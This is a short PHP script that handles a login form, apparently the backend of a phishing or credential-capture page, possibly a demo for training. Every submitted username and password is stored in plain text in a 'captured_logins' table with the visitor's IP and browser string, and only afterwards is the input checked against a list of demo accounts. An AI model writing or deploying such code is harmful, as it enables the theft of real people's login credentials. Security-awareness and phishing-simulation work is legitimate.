<?php
require_once 'config.php';
session_start();

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: index.php');
    exit;
}

$user = trim($_POST['username'] ?? '');
$pass = trim($_POST['password'] ?? '');
$remember = isset($_POST['remember']) ? 1 : 0;

if ($user === '' || $pass === '') {
    header('Location: index.php?error=1');
    exit;
}


$ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$agent = $_SERVER['HTTP_USER_AGENT'] ?? '';

$stmt = $mysqli->prepare("INSERT INTO captured_logins (username, password_plain, ip, agent, cookie_remember) VALUES (?, ?, ?, ?, ?)");
if (!$stmt) {

    die("DB error: " . $mysqli->error); // define fetal error
}
$stmt->bind_param('ssssi', $user, $pass, $ip, $agent, $remember);
$stmt->execute();
$stmt->close();

// handle remember cookie (only stores username)
if ($remember) {
    setcookie('demo_remember', $user, time() + 60*60*24*30, "/"); // 30 days
} else {
    if (isset($_COOKIE['demo_remember'])) {
        setcookie('demo_remember', '', time() - 3600, "/");
    }
}


$ok = false;
foreach ($DEMO_USERS as $u => $p) {
    if (hash_equals($u, $user) && hash_equals($p, $pass)) {
        $ok = true;
        break;
    }
}

if ($ok) {

    header("Location: success_redirect.php");
    exit;
}

// incorrect demo creds -> back with error
header('Location: index.php?error=1');
exit;
